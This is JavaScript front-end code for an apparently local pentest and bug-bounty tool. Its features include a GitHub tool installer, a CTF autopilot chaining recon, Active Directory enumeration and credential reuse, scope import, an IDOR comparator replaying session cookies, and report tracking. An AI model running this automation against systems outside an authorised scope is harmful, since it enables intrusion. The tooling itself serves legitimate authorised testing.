        ? (S.reg.tools.find((t) => t.id === tool.id)?.installed ? `✓ ${tool.needs} est installé` : `Terminé, mais ${tool.needs} reste introuvable dans le PATH`)
        : m.kind === "apt" ? `Échec (${exitText(j)}). ${APT_HELP}` : `Échec (${exitText(j)}) : regarde la sortie ci-dessus`;
    });
  } catch (e) { toast(e.message, true); }
}

async function runAptInstall(what) {
  try {
    const job = await api("/api/install/apt", { method: "POST", body: { what } });
    $("#inst-status").textContent = "Installation des paquets… (autorise-la dans la fenêtre de ton système si elle s'ouvre)";
    await trackInstall(job, $("#inst-log"), async (j) => {
      await recheckTools();
      if (j.status !== "done") $("#inst-status").textContent = `Échec (${exitText(j)}). ${APT_HELP}`;
      else if (what !== "all" && !S.reg.prereq[what]) $("#inst-status").textContent = `✓ ${what} est installé : tu peux lancer les installations qui en ont besoin`;
    });
  } catch (e) { toast(e.message, true); }
}
const APT_HELP = "Si aucune fenêtre d'autorisation ne s'est ouverte, copie la commande dans ton terminal.";

async function deleteTool(t) {
  if (!confirm(`Supprimer l'outil perso « ${t.name} » ?`)) return;
  try { await api(`/api/tools/${t.id}`, { method: "DELETE" }); toast("Outil supprimé"); await reloadTools(); }
  catch (e) { toast(e.message, true); }
}

// ── Ajout d'outils : créer, importer, installer depuis GitHub ─────────────────
const T = { plan: null, keep: { options: [], modes: {} } };

function showPane(id) {
  document.querySelectorAll("#tool-tabs .tab").forEach((b) => b.classList.toggle("active", b.dataset.pane === id));
  // getAttribute : un champ name="id" masquerait form.id
  document.querySelectorAll("#dlg-tool .pane").forEach((p) => (p.hidden = p.getAttribute("id") !== id));
}

function toolDialog(prefill = {}, pane = "pane-create") {
  const f = $("#pane-create");
  f.reset();
  T.keep = { options: prefill.options || [], modes: prefill.modes || {} };
  f.elements.noisy.checked = !!prefill.noisy;
  $("#tool-phase").replaceChildren(...Object.entries(S.reg.phases).map(([id, l]) => h("option", { value: id }, l)));
  for (const k of ["name", "id", "phase", "needs", "cmd", "help"]) if (prefill[k] != null) f.elements[k].value = prefill[k];
  f.elements.highlight.value = (prefill.highlight || []).join("\n");
  $("#tool-error").textContent = ""; $("#import-error").textContent = "";
  showPane(pane);
  if (!$("#dlg-tool").open) $("#dlg-tool").showModal();
  updateVars();
}

function updateVars() {
  const cmd = $("#pane-create").elements.cmd.value;
  const vars = [...new Set([...cmd.matchAll(/\{(\w+)\}/g)].map((m) => m[1]))];
  $("#tool-vars").textContent = vars.length ? `Détectées : ${vars.join(", ")}` : "";
}

async function submitTool(e) {
  e.preventDefault();
  const body = Object.fromEntries(new FormData($("#pane-create")).entries());
  body.highlight = body.highlight.split("\n").map((x) => x.trim()).filter(Boolean);
  body.noisy = body.noisy === "on";
  if (T.keep.options.length) body.options = T.keep.options;
  if (Object.keys(T.keep.modes).length) body.modes = T.keep.modes;
  try {
    const t = await api("/api/tools", { method: "POST", body });
    $("#dlg-tool").close(); S.phase = t.phase; await reloadTools();
    toast(`« ${t.name} » ajouté${t.installed ? "" : " (binaire introuvable pour l'instant)"}`);
  } catch (err) { $("#tool-error").textContent = err.message; }
}

async function submitImport(e) {
  e.preventDefault();
  const f = new FormData($("#pane-import"));
  try {
    const tools = await api("/api/tools/import", { method: "POST", body: { url: f.get("url"), text: f.get("text") } });
    $("#dlg-tool").close(); await reloadTools();
    toast(`${tools.length} outil(s) importé(s) : ${tools.map((t) => t.name).join(", ")}`);
  } catch (err) { $("#import-error").textContent = err.message; }
}

async function analyzeRepo(e) {
  e.preventDefault();
  const url = new FormData($("#gh-form")).get("url").trim();
  const box = $("#gh-plan");
  $("#gh-log").hidden = true; $("#gh-after").replaceChildren();
  box.replaceChildren(h("p", { class: "muted" }, "Analyse du dépôt…"));
  try {
    const p = await api("/api/install/plan", { method: "POST", body: { url } });
    T.plan = p;
    const first = p.methods.findIndex((m) => m.available);
    const methods = p.methods.map((m, i) => h("label", { class: "method" + (m.available ? "" : " off") },
      h("input", { type: "radio", name: "method", value: m.kind, checked: i === first, disabled: !m.available }),
      h("div", { class: "grow" }, h("strong", {}, m.label), m.available ? null : h("span", { class: "muted small" }, `  (${m.argv[0]} non installé)`),
        h("pre", { class: "preview" }, m.command))));
    box.replaceChildren(...[
      h("div", { class: "repo" }, h("strong", {}, p.repo), `  ★ ${p.stars}`,
        p.archived ? h("span", { class: "badge warn" }, " archivé") : null,
        h("div", { class: "muted small" }, p.description),
        h("div", { class: "muted small" }, `Dernière mise à jour : ${(p.updated || "").slice(0, 10)}`)),
      p.definition ? h("p", { class: "hint" }, "Ce dépôt fournit sa propre définition ChocoScan. ",
        h("button", { class: "small", onclick: () => importProvided(p.definition) }, "L'importer")) : null,
      ...methods,
      h("div", { class: "row" }, h("button", { onclick: runInstall, disabled: first < 0 }, "Installer")),
    ].filter(Boolean));     // un null passé à replaceChildren s'afficherait « null »
  } catch (err) { box.replaceChildren(h("p", { class: "error" }, err.message)); }
}

async function importProvided(text) {
  try {
    const tools = await api("/api/tools/import", { method: "POST", body: { text } });
    await reloadTools(); toast(`${tools.length} outil(s) importé(s)`);
  } catch (err) { toast(err.message, true); }
}

async function runInstall() {
  const kind = ($("#gh-plan input[name=method]:checked") || {}).value;
  if (!kind) return;
  const m = T.plan.methods.find((x) => x.kind === kind);
  if (!confirm(`Lancer cette commande sur ta machine ?\n\n${m.command}`)) return;
  try {
    const job = await api("/api/install/run", { method: "POST", body: { url: T.plan.url, kind } });
    $("#gh-after").replaceChildren(h("button", { class: "danger small", onclick: () =>
      api(`/api/workspaces/_install/jobs/${job.id}`, { method: "DELETE" }).catch((e) => toast(e.message, true)) }, "Arrêter"));
    await trackInstall(job, $("#gh-log"), installFinished);
  } catch (err) { toast(err.message, true); }
}

const exitText = (job) => (job.returncode == null ? "interrompu" : `code ${job.returncode}`);

function installFinished(job) {
  const ok = job.status === "done";
  const m = T.plan.methods.find((x) => job.command === x.command) || {};
  $("#gh-after").replaceChildren(...[
    h("p", { class: ok ? "" : "error" }, ok ? "Installation terminée." : `Échec (${exitText(job)}). Regarde la sortie ci-dessus.`),
    ok && m.kind !== "clone" ? h("button", { onclick: () => toolDialog({
      name: T.plan.repo.split("/")[1], id: T.plan.suggested_id, needs: m.binary || T.plan.suggested_id,
      phase: S.phase in S.reg.phases ? S.phase : "recon", cmd: `${m.binary || T.plan.suggested_id} `,
      help: T.plan.description.slice(0, 140) }) }, "Créer le bouton pour cet outil") : null,
    ok && m.kind === "clone" ? h("p", { class: "muted small" }, "Dépôt cloné. Crée un outil dont la commande pointe vers le script voulu (chemin complet).") : null,
  ].filter(Boolean));
  reloadTools();
}

// ── Tableau de bord ───────────────────────────────────────────────────────────
const STATUS_CLASS = { "fait": "ok", "en cours": "run", "à faire": "todo", "rien à énumérer": "na", "pas de domaine": "na" };

function dashboardBlock() {
  const box = h("div", { class: "dash" }, h("p", { class: "muted" }, "Chargement…"));
  api(`/api/workspaces/${S.ws}/dashboard`)
    .then((d) => { if (box.isConnected) box.replaceChildren(...(aiOn() ? [aiPanel()] : []), ...renderDashboard(d)); })
    .catch((e) => box.replaceChildren(h("p", { class: "error" }, e.message)));
  return box;
}

let dashTimer;
function scheduleDash() {
  if (S.phase !== "dashboard") return;
  clearTimeout(dashTimer); dashTimer = setTimeout(() => render({ keep: true }), 400);
}

function goTab(id) { S.phase = id; render(); }

async function doAction(a) {
  if (a.kind === "playbook") {
    const pb = S.reg.playbooks.find((p) => p.id === a.target);
    if (pb) await startPlaybook(pb);
  } else if (a.kind === "tool") {
    const t = S.reg.tools.find((x) => x.id === a.target);
    if (t && t.installed) runDialog(t); else toast(`${t ? t.needs : a.target} n'est pas installé`, true);
  } else if (a.kind === "domain") {
    try { await setDomain(a.target); if (S.state.hosts_missing) await hostsDialog(); }
    catch (e) { toast(e.message, true); }
  } else if (a.kind === "hosts") {
    await hostsDialog();
  } else if (a.kind === "verify") {
    await verifyCve(null, true);
  } else if (a.kind === "cves") {
    await lookupCves(true);
  } else if (a.kind === "tab") goTab(a.target);
}

// ── Pilote automatique ────────────────────────────────────────────────────────
function autopilotBar(d) {
  const reel = S.state.mode !== "ctf";
  const bar = h("div", { class: "autopilot" },
    h("div", { class: "grow" }, h("strong", {}, "🚀 Pilote automatique"),
      h("div", { class: "muted small" }, reel
        ? "Disponible en mode CTF seulement : en mode réel ou bug bounty, tu choisis ce que tu lances."
        : "Recon complète, puis énumération SMB/AD, Active Directory et réutilisation des identifiants selon ce qui est trouvé, puis tous les ports. Un rapport résume tout à la fin.")),
    h("span", { class: "ap-reports" }),
    h("button", { onclick: startAutopilot, disabled: reel || d.busy,
      title: d.busy ? "Un playbook tourne déjà" : "" }, "Tout lancer"));
  api(`/api/workspaces/${S.ws}/rapports`).then((list) => {
    if (list.length) bar.querySelector(".ap-reports").replaceChildren(
      h("button", { class: "ghost small", onclick: () => showReport(list[0]), title: list[0] }, "📄 Dernier rapport"));
  }).catch(() => {});
  return bar;
}

async function startAutopilot() {
  if (!confirm(`Lancer le pilote automatique sur ${S.state.target}${S.state.domain ? " / " + S.state.domain : ""} ?\n\n` +
    "Il enchaîne la recon, l'énumération et l'Active Directory selon les ports trouvés, dans le scope de la cible. Tu peux l'arrêter à tout moment.")) return;
  try { const run = await api(`/api/workspaces/${S.ws}/autopilot`, { method: "POST" }); upsertRun(run); render(); toast("Pilote automatique lancé"); }
  catch (e) { toast(e.message, true); }
}

async function showReport(name) {
  try {
    const text = await api(`/api/workspaces/${S.ws}/rapports/${encodeURIComponent(name)}`);
    $("#xpl-title").textContent = `Rapport du pilote : ${name}`;
    $("#xpl-body").replaceChildren(
      h("div", { class: "row left" },
        h("button", { class: "small", onclick: () => download(`/api/workspaces/${S.ws}/rapports/${encodeURIComponent(name)}`, name) }, "Télécharger (.md)"),
        h("button", { class: "ghost small", onclick: () => copy(text) }, "Copier")),
      h("pre", { class: "xpl-code report-md" }, text));
    if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
  } catch (e) { toast(e.message, true); }
}

// ── Bug bounty ────────────────────────────────────────────────────────────────
function bountyBar(d) {
  const b = d.bounty;
  const pb = S.reg.playbooks.find((p) => p.id === "recon-bugbounty");
  return h("div", { class: "autopilot bounty" },
    h("div", { class: "grow" }, h("strong", {}, "🐞 Bug bounty"),
      h("div", { class: "muted small" },
        `Scope : ${S.state.scope.join(", ")}` + (b.exclude.length ? ` · exclus : ${b.exclude.join(", ")}` : "") +
        (b.header ? ` · en-tête : ${b.header}` : " · aucun en-tête de programme") +
        (b.rate_limit ? ` · débit max : ${b.rate_limit} req/s` : "")),
      h("div", { class: "muted small" }, "Les scanners et les bots IA trouvent vite le facile, souvent déjà signalé. Tes chances : contrôle d'accès (deux comptes), logique métier, nouveaux assets, et un rapport vérifié à la main.")),
    h("div", { class: "bb-btns" },
      h("button", { class: "ghost small", onclick: scopeImportDialog, title: "Coller le scope copié depuis HackerOne, YesWeHack ou Intigriti" }, "📥 Importer le scope"),
      burpButton(),
      h("button", { class: "ghost small", onclick: () => { N.doc = "bug-bounty"; localStorage.setItem("chocodoc", N.doc); goTab("notes"); } }, "📋 Méthodo et checklist")),
    ...(pb ? [h("button", { onclick: () => startPlaybook(pb), disabled: d.busy, title: pb.help }, "Recon bug bounty")] : []));
}

const newsTotal = (b) => Object.values(b.news || {}).reduce((x, y) => x + y, 0);
const fmtDate = (ts) => new Date(ts * 1000).toLocaleString("fr-FR", { dateStyle: "short", timeStyle: "short" });

function burpButton() {
  return h("button", { class: "ghost small", title: "Fichier de scope pour Burp : Settings > Project > Scope > ⚙ > Load options (mode avancé)",
    onclick: () => download(`/api/workspaces/${S.ws}/burp-scope.json`, `${S.ws}-burp-scope.json`) }, "⬇ Scope Burp");
}

// Surveillance : ce qui est apparu depuis la dernière visite
function newsPanel(d) {
  const b = d.bounty;
  const total = newsTotal(b);
  const box = h("div", { class: "panel", id: "bb-news" });
  const pb = S.reg.playbooks.find((p) => p.id === "recon-bugbounty");
  const since = b.seen_ts ? `depuis ta dernière visite (${fmtDate(b.seen_ts)})` : "depuis le début";
  const last = b.last_recon ? ` · dernière recon : ${fmtDate(b.last_recon)}` : "";
  const markSeen = async () => {
    try { await api(`/api/workspaces/${S.ws}/nouveautes/vu`, { method: "POST" }); toast("Tout est marqué comme vu"); render(); }
    catch (e) { toast(e.message, true); }
  };
  const every = h("select", { title: "Seulement quand ChocoScan est lancé", onchange: async (e) => {
    try { await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { recon_every_days: Number(e.target.value) } });
      toast(Number(e.target.value) ? "Recon planifiée" : "Recon planifiée arrêtée"); await refreshState(); }
    catch (err) { toast(err.message, true); } } },
    [[0, "jamais"], [1, "chaque jour"], [3, "tous les 3 jours"], [7, "chaque semaine"], [14, "toutes les 2 semaines"], [30, "chaque mois"]]
      .map(([v, l]) => h("option", { value: v, selected: (b.recon_every_days || 0) === v }, l)));
  const buttons = h("div", { class: "row left wrap" },
    total ? h("button", { class: "small", onclick: markSeen }, "Tout marquer comme vu") : null,
    pb ? h("button", { class: "ghost small", onclick: () => startPlaybook(pb), disabled: d.busy, title: "Relance subfinder, httpx, gau et katana : seules les nouveautés seront signalées" }, "Relancer la recon") : null,
    h("label", { class: "inline small" }, "Relancer seule : ", every));
  box.append(h("h3", {}, total ? `🆕 ${total} nouveauté(s) ${since}` : "🆕 Nouveautés"),
    h("p", { class: "muted small" }, total
      ? (b.seen_ts ? "Nouveaux sous-domaines, sites et URLs : souvent les cibles les moins testées." + last
        : "Première recon : tout est nouveau. Marque tout comme vu, puis relance la recon dans quelques jours pour ne voir que ce qui apparaît." + last)
      : `Rien de nouveau ${since}${last}. Relance la recon régulièrement : un nouveau sous-domaine est souvent la meilleure piste.`),
    buttons);
  if (!total) return box;
  const lists = h("div", { class: "news-grid" }, h("p", { class: "muted" }, "Chargement…"));
  box.append(lists);
  api(`/api/workspaces/${S.ws}/nouveautes?limit=50`).then((n) => {
    const LABEL = { subdomain: "Sous-domaines", site: "Sites vivants", url: "URLs" };
    lists.replaceChildren(...Object.entries(LABEL).filter(([k]) => n.counts[k]).map(([k, label]) =>
      h("div", {}, h("strong", {}, `${label} (${n.counts[k]})`),
        h("ul", { class: "endpoints mono small" }, n.items[k].map((e) => h("li", { title: fmtDate(e.ts) },
          k === "subdomain" ? e.item : h("a", { href: e.item, target: "_blank", rel: "noreferrer" }, e.item))),
          ...(n.counts[k] > n.items[k].length ? [h("li", { class: "muted" }, `… et ${n.counts[k] - n.items[k].length} autre(s)`)] : [])))));
  }).catch((e) => lists.replaceChildren(h("p", { class: "error" }, e.message)));
  return box;
}

// Captures d'écran des sites vivants (httpx -ss)
const capCache = new Map();
async function captureURL(file) {
  const key = `${S.ws}/${file}`;
  if (!capCache.has(key)) {
    const res = await fetch(`/api/workspaces/${S.ws}/captures/file?path=${encodeURIComponent(file)}`, { headers: { "X-Token": TOKEN } });
    if (!res.ok) throw new Error("capture introuvable");
    capCache.set(key, URL.createObjectURL(await res.blob()));
  }
  return capCache.get(key);
}

function capturesPanel(d) {
  const box = h("div", { class: "panel" }, h("h3", {}, "Captures d'écran"));
  const tool = S.reg.tools.find((t) => t.id === "httpx-captures");
  const empty = () => box.append(h("p", { class: "muted small" }, d.bounty.live
    ? "Aucune capture : lance « Captures d'écran » (httpx -ss) pour voir tous les sites d'un coup d'œil (logins, panneaux d'admin, pages par défaut, erreurs). "
    : "Les captures arrivent après httpx (sites vivants). ",
    ...(tool && d.bounty.live ? [h("button", { class: "small", onclick: () => tool.installed ? runDialog(tool) : toast(`${tool.needs} n'est pas installé`, true) }, "Lancer les captures")] : [])));
  if (!d.bounty.captures) { empty(); return box; }
  const q = h("input", { placeholder: "Filtrer (URL, titre, statut)…" });
  const grid = h("div", { class: "gallery" });
  box.append(h("div", { class: "row left" }, q, h("span", { class: "muted small" }, "Clique sur une image pour l'agrandir.")), grid);
  api(`/api/workspaces/${S.ws}/captures`).then((caps) => {
    if (!caps.length) { box.replaceChildren(box.firstChild); empty(); return; }
    const draw = () => {
      const f = q.value.toLowerCase();
      grid.replaceChildren(...caps.filter((c) => !f || `${c.url} ${c.title} ${c.status}`.toLowerCase().includes(f)).slice(0, 120).map((c) => {
        const img = h("img", { alt: c.url, loading: "lazy" });
        captureURL(c.file).then((u) => { img.src = u; }).catch(() => img.replaceWith(h("div", { class: "muted small cap-missing" }, "image absente")));
        return h("figure", { class: "cap", onclick: () => showCapture(c) }, img,
          h("figcaption", { class: "small" },
            h("span", { class: c.status ? `st-${String(c.status)[0]}` : "" }, c.status ? `${c.status} ` : ""),
            h("a", { href: c.url, target: "_blank", rel: "noreferrer", onclick: (e) => e.stopPropagation() }, c.url),
            c.title ? h("div", { class: "muted" }, c.title) : ""));
      }));
    };
    q.oninput = draw;
    draw();
  }).catch((e) => box.append(h("p", { class: "error" }, e.message)));
  return box;
}

async function showCapture(c) {
  try {
    $("#xpl-title").textContent = c.url;
    $("#xpl-body").replaceChildren(
      h("p", { class: "muted small" }, [c.status, c.title].filter(Boolean).join(" · ") || " ",
        " ", h("a", { href: c.url, target: "_blank", rel: "noreferrer" }, "Ouvrir le site")),
      h("img", { class: "cap-full", src: await captureURL(c.file), alt: c.url }));
    if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
  } catch (e) { toast(e.message, true); }
}

// Import du scope d'un programme (HackerOne, YesWeHack, Intigriti)
function scopeImportDialog() {
  const text = h("textarea", { rows: 10, placeholder: "Colle ici la section « Scope » de la page du programme (in scope ET out of scope), ou le CSV exporté depuis HackerOne." });
  const out = h("div");
  const analyse = async () => {
    if (!text.value.trim()) { toast("Colle d'abord le scope du programme", true); return; }
    try { showScopeProposal(await api("/api/scope/parse", { method: "POST", body: { text: text.value } }), out); }
    catch (e) { toast(e.message, true); }
  };
  const file = h("input", { type: "file", accept: ".csv,.txt,text/csv,text/plain", onchange: async (e) => {
    const f = e.target.files[0]; if (!f) return;
    text.value = await f.text(); analyse();
  } });
  $("#xpl-title").textContent = "Importer le scope d'un programme";
  $("#xpl-body").replaceChildren(
    h("p", { class: "muted small" }, "HackerOne : bouton « Download CSV » de l'onglet Scope, ou copier-coller. YesWeHack, Intigriti, Bugcrowd : copie le tableau des cibles, avec la partie « Out of scope ». Rien n'est appliqué avant ta relecture."),
    text,
    h("div", { class: "row left" }, h("button", { onclick: analyse }, "Analyser"), h("label", { class: "small" }, "ou un fichier CSV ", file)),
    out);
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
  text.focus();
}

function showScopeProposal(p, out) {
  const target = S.state.target;
  const covers = (host, list) => list.some((e) => host === e || host.endsWith("." + e));
  const isIp = /^[\d.:/]+$/.test(target);
  const notes = [...p.notes];
  let scope = [...p.scope];
  if (!isIp && scope.length && !covers(target, scope)) {
    notes.unshift(`La cible du workspace (${target}) n'apparaît pas dans le scope importé : elle est ajoutée pour que les outils puissent encore la viser. Retire-la si elle n'est pas éligible.`);
    scope = [target, ...scope];
  }
  const excluded = !isIp && covers(target, p.exclude);
  const scopeIn = h("textarea", { rows: Math.min(8, Math.max(2, scope.length)) }); scopeIn.value = scope.join("\n");
  const exclIn = h("textarea", { rows: Math.min(8, Math.max(2, p.exclude.length)) }); exclIn.value = p.exclude.join("\n");
  const headerIn = h("input", { value: p.header || S.state.header || "", placeholder: "X-Bug-Bounty: ton_pseudo" });
  const rateIn = h("input", { type: "number", min: 0, step: "0.5", value: p.rate || S.state.rate_limit || "", placeholder: "aucun", size: 6 });
  const lines = (t) => t.value.split(/[\n,]/).map((x) => x.trim()).filter(Boolean);
  const apply = async () => {
    try {
      await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { scope: lines(scopeIn), exclude: lines(exclIn), header: headerIn.value.trim(), rate_limit: Number(rateIn.value) || 0 } });
      toast("Scope du programme appliqué"); $("#dlg-exploit").close(); await refreshState();
    } catch (e) { toast(e.message, true); }
  };
  out.replaceChildren(...[
    h("h4", {}, `Proposition (lu comme : ${p.format})`),
    !p.scope.length ? h("p", { class: "error" }, "Aucun domaine, URL ou IP reconnu dans le scope : vérifie ce que tu as collé.") : null,
    excluded ? h("p", { class: "error" }, `La cible du workspace (${target}) est dans les exclusions du programme : l'import sera refusé. Crée un workspace sur un asset éligible.`) : null,
    h("div", { class: "row left top" },
      h("label", { class: "grow" }, `Dans le scope (${scope.length})`, scopeIn),
      h("label", { class: "grow" }, `Exclus (${p.exclude.length})`, exclIn)),
    h("div", { class: "row left" }, h("label", { class: "grow" }, "En-tête demandé par le programme", headerIn),
      h("label", {}, "Débit max (req/s)", rateIn)),
    notes.length ? h("ul", { class: "small warn-list" }, notes.map((n) => h("li", {}, n))) : null,
    p.ignored.length ? h("details", {}, h("summary", { class: "small" }, `${p.ignored.length} élément(s) ignoré(s) (applis mobiles, code source, autres types)`),
      h("ul", { class: "mono small" }, p.ignored.slice(0, 100).map((x) => h("li", {}, x)))) : null,
    h("p", { class: "muted small" }, "Le scope actuel du workspace sera remplacé. Un domaine couvre ses sous-domaines ; les exclusions passent toujours avant."),
    h("div", { class: "row left" }, h("button", { onclick: apply, disabled: excluded }, "Appliquer au workspace"))].filter(Boolean));
}

// ── Comparateur deux comptes (IDOR) ──────────────────────────────────────────
const ID_URL = /[?&][\w-]*(id|uid|uuid|user|account|order|invoice|doc|file|num|no)=[\w-]+|\/\d{2,}(\/|$|\?)|\/[0-9a-f]{8}-[0-9a-f]{4}-/i;

function abPanel() {
  const st = S.state, acc = st.accounts || {};
  const ta = (v, ph, rows = 3) => { const t = h("textarea", { rows, placeholder: ph, spellcheck: "false" }); t.value = v || ""; return t; };
  const aH = ta(acc.a_headers, "Cookie: session=…   (ou Authorization: Bearer …)");
  const bH = ta(acc.b_headers, "Cookie: session=…");
  const aM = h("input", { value: acc.a_marker || "", placeholder: "ex : alice@test.com, n° de commande…" });
  const bM = h("input", { value: acc.b_marker || "", placeholder: "ex : bob@test.com" });
  const reqs = ta((st.ab_requests || []).join("\n"),
    "GET https://app.site.com/api/orders/1234\nhttps://app.site.com/account/invoices/88.pdf\nPOST https://app.site.com/api/orders/1234/cancel {}", 7);
  const tool = S.reg.tools.find((t) => t.id === "ab-compare");
  const body = () => ({ a_headers: aH.value, a_marker: aM.value, b_headers: bH.value, b_marker: bM.value,
    requests: reqs.value.split("\n").map((x) => x.trim()).filter(Boolean) });
  const save = async (quiet = false) => {
    const ws = S.ws;
    try { const r = await api(`/api/workspaces/${ws}/ab`, { method: "PUT", body: body() });
      if (!quiet) toast(`Comparateur enregistré (${r.requests} requête(s))`);
      const fresh = await fetchState(ws);
      if (S.ws !== ws) return false;
      S.state = fresh; return true; }
    catch (e) { toast(e.message, true); return false; }
  };
  const suggest = async () => {
    try {
      const r = await api(`/api/workspaces/${S.ws}/endpoints?limit=5000`);
      const api_routes = st.findings.filter((f) => f.source === "js" && f.title.startsWith("Route d'API") && f.url).map((f) => f.url);
      const have = new Set(reqs.value.split("\n").map((x) => x.trim().replace(/^(GET|HEAD)\s+/i, "")));
      const add = [...new Set([...r.items.filter((u) => ID_URL.test(u)), ...api_routes])].filter((u) => !have.has(u)).slice(0, 40);
      if (!add.length) { toast("Aucune URL à identifiant dans les URLs collectées"); return; }
      reqs.value = [reqs.value.trim(), ...add.map((u) => `GET ${u}`)].filter(Boolean).join("\n");
      toast(`${add.length} URL(s) ajoutée(s) : garde surtout celles qui touchent les objets de A`);
    } catch (e) { toast(e.message, true); }
  };
  const run = async () => { if (await save(true) && tool) runDialog(tool); };
  const acct = (label, hdr, marker) => h("div", { class: "ab-acc grow" }, h("strong", {}, label),
    h("label", {}, "En-têtes de session (un par ligne)", hdr), h("label", {}, "Donnée qui n'appartient qu'à ce compte", marker));
  return h("div", { class: "panel ab" },
    h("h3", {}, "👥 Comparateur deux comptes (IDOR, contrôle d'accès)"),
    h("p", { class: "muted small" }, "Crée deux comptes de test, A et B. Connecte-toi avec chacun et copie l'en-tête Cookie (ou Authorization) de chaque session depuis Burp ou les outils du navigateur. Liste ensuite des requêtes faites avec A qui touchent SES objets : commandes, factures, profil, routes d'API. ChocoScan les rejoue avec la session de B, puis sans session, et signale ce que B ou un visiteur ne devrait pas voir."),
    h("div", { class: "row left top wrap" }, acct("Compte A (propriétaire)", aH, aM), acct("Compte B (l'autre utilisateur)", bH, bM)),
    h("label", {}, "Requêtes du compte A : « GET url », « POST url corps » ou juste l'URL", reqs),
    h("div", { class: "row left wrap" },
      h("button", { onclick: () => save() }, "Enregistrer"),
      h("button", { class: "ghost small", onclick: suggest, title: "URLs collectées avec un identifiant (?id=, /orders/1234, UUID) et routes d'API du JavaScript" }, "+ URLs à identifiant"),
      tool ? h("button", { class: "small", onclick: run }, "Lancer la comparaison") : null),
    h("p", { class: "muted small" }, "Les sessions restent dans state.json sur ta machine et n'apparaissent ni dans les commandes ni dans les rapports. POST, PUT, PATCH et DELETE ne partent que si tu coches l'option au lancement : ils peuvent modifier des données, utilise uniquement tes comptes de test. La donnée propre à A (e-mail, pseudo) rend le verdict fiable : si elle apparaît dans la réponse de B, c'est une IDOR."));
}

// ── Mes rapports (suivi des soumissions) ──────────────────────────────────────
const SUB_STATUSES = ["brouillon", "envoyé", "trié", "doublon", "informatif", "non applicable", "résolu", "payé"];
const SUB_CLASS = { "payé": "win", "résolu": "win", "trié": "run", "doublon": "bad", "informatif": "muted", "non applicable": "muted" };

function submissionDialog(prefill = {}, existing = null) {
  const v = { platform: "", link: "", severity: "", status: "envoyé", bounty: 0, note: "", ...prefill, ...(existing || {}) };
  const title = h("input", { value: v.title || "" });
  const platform = h("select", {}, ["", "HackerOne", "YesWeHack", "Intigriti", "Bugcrowd", "Programme privé"].map((x) =>
    h("option", { value: x, selected: v.platform === x }, x || "—")));
  const link = h("input", { value: v.link, placeholder: "https://hackerone.com/reports/…" });
  const sev = h("select", {}, ["", "critical", "high", "medium", "low", "info"].map((x) => h("option", { value: x, selected: v.severity === x }, x || "—")));
  const status = h("select", {}, SUB_STATUSES.map((x) => h("option", { value: x, selected: v.status === x }, x)));
  const bounty = h("input", { type: "number", min: 0, step: 50, value: v.bounty || "", placeholder: "0", size: 8 });
  const note = h("textarea", { rows: 3, placeholder: "Réponse du triage, ce que tu retiens…" }); note.value = v.note || "";
  const submit = async () => {
    const body = { title: title.value, platform: platform.value, link: link.value.trim(), severity: sev.value,
      status: status.value, bounty: Number(bounty.value) || 0, note: note.value, finding: v.finding || "" };
    try {
      await api(existing ? `/api/workspaces/${S.ws}/submissions/${existing.id}` : `/api/workspaces/${S.ws}/submissions`,
        { method: existing ? "PATCH" : "POST", body });
      toast(existing ? "Rapport mis à jour" : "Rapport ajouté à « Mes rapports »"); $("#dlg-exploit").close(); await refreshState();
    } catch (e) { toast(e.message, true); }
  };
  $("#xpl-title").textContent = existing ? "Modifier le rapport" : "Suivre un rapport";
  $("#xpl-body").replaceChildren(
    h("label", {}, "Titre", title),
    h("div", { class: "row left wrap" }, h("label", {}, "Plateforme", platform), h("label", {}, "Sévérité", sev),
      h("label", {}, "Statut", status), h("label", {}, "Prime (€ ou $)", bounty)),
    h("label", {}, "Lien du rapport sur la plateforme", link),
    h("label", {}, "Notes", note),
    h("div", { class: "row left" }, h("button", { onclick: submit }, existing ? "Enregistrer" : "Ajouter")));
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
}

function submissionsPanel() {
  const box = h("div", { class: "panel", id: "bb-subs" }, h("h3", {}, "📌 Mes rapports"), h("p", { class: "muted" }, "Chargement…"));
  api("/api/submissions").then((all) => {
    const mine = all.items.filter((x) => x.workspace === S.ws);
    const s = all.stats;
    const patch = async (x, change) => {
      try { await api(`/api/workspaces/${S.ws}/submissions/${x.id}`, { method: "PATCH", body: { ...x, ...change } }); toast("Rapport mis à jour"); render(); }
      catch (e) { toast(e.message, true); }
    };
    const del = async (x) => {
      if (!confirm(`Retirer « ${x.title} » de tes rapports ?`)) return;
      try { await api(`/api/workspaces/${S.ws}/submissions/${x.id}`, { method: "DELETE" }); render(); } catch (e) { toast(e.message, true); }
    };
    box.replaceChildren(...[
      h("h3", {}, "📌 Mes rapports"),
      s.sent ? h("p", { class: "small" }, `Tous programmes : ${s.sent} envoyé(s) · ${s.pending} en attente · ${s.paid} payé(s) · `,
        h("span", { class: s.duplicate_rate >= 0.5 ? "bad-text" : "" }, `${s.duplicates} doublon(s) (${Math.round(s.duplicate_rate * 100)} % des rapports clos)`),
        s.total_bounty ? ` · ${s.total_bounty.toLocaleString("fr-FR")} € / $ reçus` : "",
        s.expected_bounty ? ` · ${s.expected_bounty.toLocaleString("fr-FR")} € / $ annoncés, pas encore payés` : "") : null,
      s.duplicate_rate >= 0.5 && s.sent >= 4 ? h("p", { class: "muted small" }, "Beaucoup de doublons : les bugs trouvés par les outils sont souvent déjà signalés. Mise sur les nouveaux assets, le contrôle d'accès et la logique métier.") : null,
      mine.length ? h("table", {}, h("tr", {}, ["Rapport", "Plateforme", "Sévérité", "Statut", "Prime", ""].map((x) => h("th", {}, x))),
        mine.map((x) => {
          const sel = h("select", { class: `sub-st ${SUB_CLASS[x.status] || ""}`, onchange: (e) => patch(x, { status: e.target.value }) },
            SUB_STATUSES.map((v) => h("option", { value: v, selected: x.status === v }, v)));
          const bounty = h("input", { type: "number", min: 0, step: 50, value: x.bounty || "", size: 7, placeholder: "0",
            onchange: (e) => patch(x, { bounty: Number(e.target.value) || 0 }) });
          return h("tr", {}, h("td", {}, x.link ? h("a", { href: x.link, target: "_blank", rel: "noreferrer" }, x.title) : x.title,
              x.note ? h("div", { class: "muted small" }, x.note.slice(0, 120)) : ""),
            h("td", {}, x.platform || ""), h("td", {}, x.severity ? h("span", { class: `badge sev sev-${x.severity}` }, x.severity) : ""),
            h("td", {}, sel), h("td", {}, bounty),
